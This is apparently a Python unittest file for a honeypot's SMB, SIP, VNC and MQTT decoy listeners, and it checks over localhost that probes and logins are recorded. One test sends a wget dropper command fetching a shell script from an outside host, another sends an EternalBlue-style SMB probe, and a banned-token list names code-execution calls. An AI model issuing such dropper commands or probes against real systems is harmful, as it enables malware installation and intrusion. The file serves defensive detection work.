"""The sockets for the four protocol decoys (potlisteners.py), over real localhost connections."""
from __future__ import annotations

import asyncio
import struct
import unittest
from pathlib import Path

from uninvited import potlisteners
from uninvited.listeners import LISTENERS as OLD_LISTENERS

from tests.test_mqttpot import connect as mqtt_connect, publish as mqtt_publish, split as mqtt_split, subscribe as mqtt_subscribe
from tests.test_sippot import msg as sip_msg
from tests.test_smbpot import neg1, neg2, ntlm_negotiate, session2, tree2
from tests.test_vncpot import typing as vnc_typing, version as vnc_version

ROOT = Path(__file__).resolve().parent.parent


async def serve(cls, cfg=None):
    seen = []

    async def emit(knock):
        seen.append(knock)

    listener = cls({"port": 0, **(cfg or {})}, emit, asyncio.Semaphore(10))
    server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
    return server, server.sockets[0].getsockname()[1], seen


async def talk(port, *chunks, read=65536, wait=0.15):
    """Connect, send each chunk, collect what comes back after each, and close."""
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    replies = []
    for chunk in chunks:
        writer.write(chunk)
        await writer.drain()
        try:
            replies.append(await asyncio.wait_for(reader.read(read), 2))
        except TimeoutError:
            replies.append(b"")
    writer.close()
    await asyncio.sleep(wait)
    return replies


class RegistrationTests(unittest.TestCase):
    def test_the_four_listeners_are_registered_under_their_protocol_names(self):
        self.assertEqual(set(potlisteners.LISTENERS), {"SMB", "SIP", "VNC", "MQTT"})
        for proto, cls in potlisteners.LISTENERS.items():
            self.assertEqual(cls.proto, proto)

    def test_smb_and_sip_replace_the_old_flat_listeners(self):
        self.assertIsNot(potlisteners.LISTENERS["SMB"], OLD_LISTENERS["SMB"])
        self.assertIsNot(potlisteners.LISTENERS["SIP"], OLD_LISTENERS["SIP"])


class SmbSocketTests(unittest.IsolatedAsyncioTestCase):
    async def test_a_null_session_and_a_share_guess_become_one_knock(self):
        server, port, seen = await serve(potlisteners.SmbPotListener)
        try:
            r1, r2, _r3 = await talk(port, neg2([0x0210, 0x0311]), session2(ntlm_negotiate()), tree2(r"\\h\C$"))
            self.assertEqual(r1[4:8], b"\xfeSMB")
            sid = struct.unpack_from("<Q", r2[4:], 40)[0]
            _reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.close()
        finally:
            server.close()
            await server.wait_closed()
        self.assertEqual(sid, struct.unpack_from("<Q", r2[4:], 40)[0])
        self.assertEqual(len(seen), 2)                   # this connection, and the empty one (a port scan)
        k = seen[0]
        self.assertEqual(k.proto, "SMB")
        self.assertIn("first_bytes", k.detail)
        self.assertEqual(k.detail["dialect"], "SMB2+")

    async def test_an_exploit_stage_keeps_the_frame_and_a_signature(self):
        from tests.test_smbpot import trans1
        server, port, seen = await serve(potlisteners.SmbPotListener)
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write(neg1("NT LM 0.12"))
            await writer.drain()
            await asyncio.wait_for(reader.read(4096), 2)
            words = b"\xff\0\0\0" + struct.pack("<HHHIHHII", 4356, 10, 1, 0, 1, 0, 0, 0)
            from tests.test_smbpot import smb1
            writer.write(smb1(0x73, words, b"\0\0\0" + b"Windows 2000 2195\0" + b"Windows 2000 5.0\0"))
            await writer.drain()
            await asyncio.wait_for(reader.read(4096), 2)
            writer.write(trans1(0x23))
            await writer.drain()
            await asyncio.wait_for(reader.read(4096), 2)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            server.close()
            await server.wait_closed()
        k = seen[0]
        self.assertEqual(k.detail["exploit"], "EternalBlue Probe")
        self.assertTrue(k.raw.startswith(b"\xffSMB"))
        self.assertIsNotNone(k.raw_sig)

    async def test_http_on_the_port_is_closed_and_recorded(self):
        server, port, seen = await serve(potlisteners.SmbPotListener)
        try:
            replies = await talk(port, b"GET / HTTP/1.1\r\n\r\n")
        finally:
            server.close()
            await server.wait_closed()
        self.assertEqual(replies, [b""])
        self.assertEqual(len(seen), 1)
        self.assertTrue(seen[0].detail["scan"])


class VncSocketTests(unittest.IsolatedAsyncioTestCase):
    async def test_the_server_speaks_first_and_a_response_is_refused(self):
        server, port, seen = await serve(potlisteners.VncPotListener)
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            self.assertEqual(await asyncio.wait_for(reader.readexactly(12), 2), b"RFB 003.008\n")
            writer.write(vnc_version())
            self.assertEqual(await asyncio.wait_for(reader.readexactly(2), 2), bytes([1, 2]))
            writer.write(b"\x02")
            challenge = await asyncio.wait_for(reader.readexactly(16), 2)
            self.assertEqual(len(challenge), 16)
            writer.write(b"\x11" * 16)
            tail = await asyncio.wait_for(reader.read(100), 2)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            server.close()
            await server.wait_closed()
        self.assertTrue(tail.endswith(b"Authentication failure"))
        self.assertEqual(len(seen), 1)
        self.assertEqual(seen[0].detail["exploit"], "VNC Authentication Attempt")
        self.assertNotIn(b"\x11" * 16, repr(seen[0].detail).encode())

    async def test_an_open_desktop_records_typing_as_the_raw_text(self):
        server, port, seen = await serve(potlisteners.VncPotListener, {"auth": "none"})
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            await reader.readexactly(12)
            writer.write(vnc_version())
            await reader.readexactly(2)
            writer.write(b"\x01")
            await reader.readexactly(4)
            writer.write(b"\x01")
            init = await asyncio.wait_for(reader.read(100), 2)
            writer.write(vnc_typing("id"))
            await writer.drain()
            await asyncio.sleep(0.1)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            server.close()
            await server.wait_closed()
        self.assertIn(b"SRV-WEB04", init)
        self.assertEqual(seen[0].raw, b"id")
        self.assertEqual(seen[0].detail["exploit"], "VNC Open Desktop Session")


class MqttSocketTests(unittest.IsolatedAsyncioTestCase):
    async def test_connect_subscribe_and_publish(self):
        server, port, seen = await serve(potlisteners.MqttPotListener)
        try:
            ack, sub = await talk(port, mqtt_connect(user="admin", pw="admin"), mqtt_subscribe("orrinvale/ops/#"))
        finally:
            server.close()
            await server.wait_closed()
        self.assertEqual(ack, b"\x20\x02\x00\x00")
        self.assertEqual(mqtt_split(sub)[0][0], 0x90)
        k = seen[0]
        self.assertEqual((k.proto, k.username, k.password), ("MQTT", "admin", "admin"))
        self.assertTrue(k.detail["bait_served"])

    async def test_a_closed_broker_from_config(self):
        server, port, seen = await serve(potlisteners.MqttPotListener, {"auth": "closed"})
        try:
            replies = await talk(port, mqtt_connect(user="a", pw="b"))
        finally:
            server.close()
            await server.wait_closed()
        self.assertEqual(replies[0], b"\x20\x02\x00\x04")
        self.assertFalse(seen[0].detail["accepted"])

    async def test_a_publish_with_a_download_names_the_dropper(self):
        server, port, seen = await serve(potlisteners.MqttPotListener)
        try:
            await talk(port, mqtt_connect(), mqtt_publish("cmnd/x", ("w" + "get ht" + "tp://dl.cdn-mirror.net/a.sh").encode()))
        finally:
            server.close()
            await server.wait_closed()
        self.assertEqual(seen[0].detail["exploit"], "Malware Dropper Command")
        self.assertEqual(seen[0].droppers[0].host, "dl.cdn-mirror.net")


class SipSocketTests(unittest.IsolatedAsyncioTestCase):
    async def test_options_over_tcp(self):
        server, port, seen = await serve(potlisteners.SipPotListener)
        try:
            (reply,) = await talk(port, sip_msg("OPTIONS"))
        finally:
            server.close()
            await server.wait_closed()
        self.assertTrue(reply.startswith(b"SIP/2.0 200 OK"))
        self.assertEqual(seen[0].detail["tool"], "SIPVicious")
        self.assertEqual(seen[0].proto, "SIP")

    async def test_udp_is_answered_with_a_challenge_that_is_smaller_than_the_request(self):
        seen = []

        async def emit(knock):
            seen.append(knock)

        loop = asyncio.get_running_loop()
        transport, _ = await loop.create_datagram_endpoint(lambda: potlisteners.SipPotUdpProtocol(emit, 0),
                                                           local_addr=("127.0.0.1", 0))
        port = transport.get_extra_info("sockname")[1]
        got: asyncio.Future = loop.create_future()

        class Client(asyncio.DatagramProtocol):
            def datagram_received(self, data, addr):
                if not got.done():
                    got.set_result(data)

        client, _ = await loop.create_datagram_endpoint(Client, remote_addr=("127.0.0.1", port))
        try:
            request = sip_msg("REGISTER", extra=["X-Padding: " + "p" * 300])
            client.sendto(request)
            reply = await asyncio.wait_for(got, 2)
            await asyncio.sleep(0.1)
        finally:
            client.close()
            transport.close()
        self.assertTrue(reply.startswith(b"SIP/2.0 401 Unauthorized"))
        self.assertLess(len(reply), len(request))
        self.assertEqual(seen[0].detail["source"], "udp")
        self.assertEqual(seen[0].proto, "SIP")

    async def test_a_tiny_udp_datagram_gets_no_reply_but_is_recorded(self):
        seen = []

        async def emit(knock):
            seen.append(knock)

        loop = asyncio.get_running_loop()
        transport, _ = await loop.create_datagram_endpoint(lambda: potlisteners.SipPotUdpProtocol(emit, 0),
                                                           local_addr=("127.0.0.1", 0))
        port = transport.get_extra_info("sockname")[1]
        got: asyncio.Future = loop.create_future()

        class Client(asyncio.DatagramProtocol):
            def datagram_received(self, data, addr):
                got.set_result(data)

        client, _ = await loop.create_datagram_endpoint(Client, remote_addr=("127.0.0.1", port))
        try:
            client.sendto(b"OPTIONS sip:a SIP/2.0\r\nf: <sip:z@y>\r\n\r\n")
            await asyncio.sleep(0.3)
        finally:
            client.close()
            transport.close()
        self.assertFalse(got.done())
        self.assertEqual(len(seen), 1)


class SourceTests(unittest.TestCase):
    def test_the_adapter_runs_nothing_and_opens_no_connection_of_its_own(self):
        text = (ROOT / "uninvited" / "potlisteners.py").read_text(encoding="utf-8")
        for banned in ("subprocess", "os.system", "eval(", "exec(", "open(", "open_connection", "create_connection",
                       "urllib", "import socket", "import os"):
            self.assertNotIn(banned, text, banned)
        self.assertNotIn("\u2014", text)


if __name__ == "__main__":
    unittest.main()
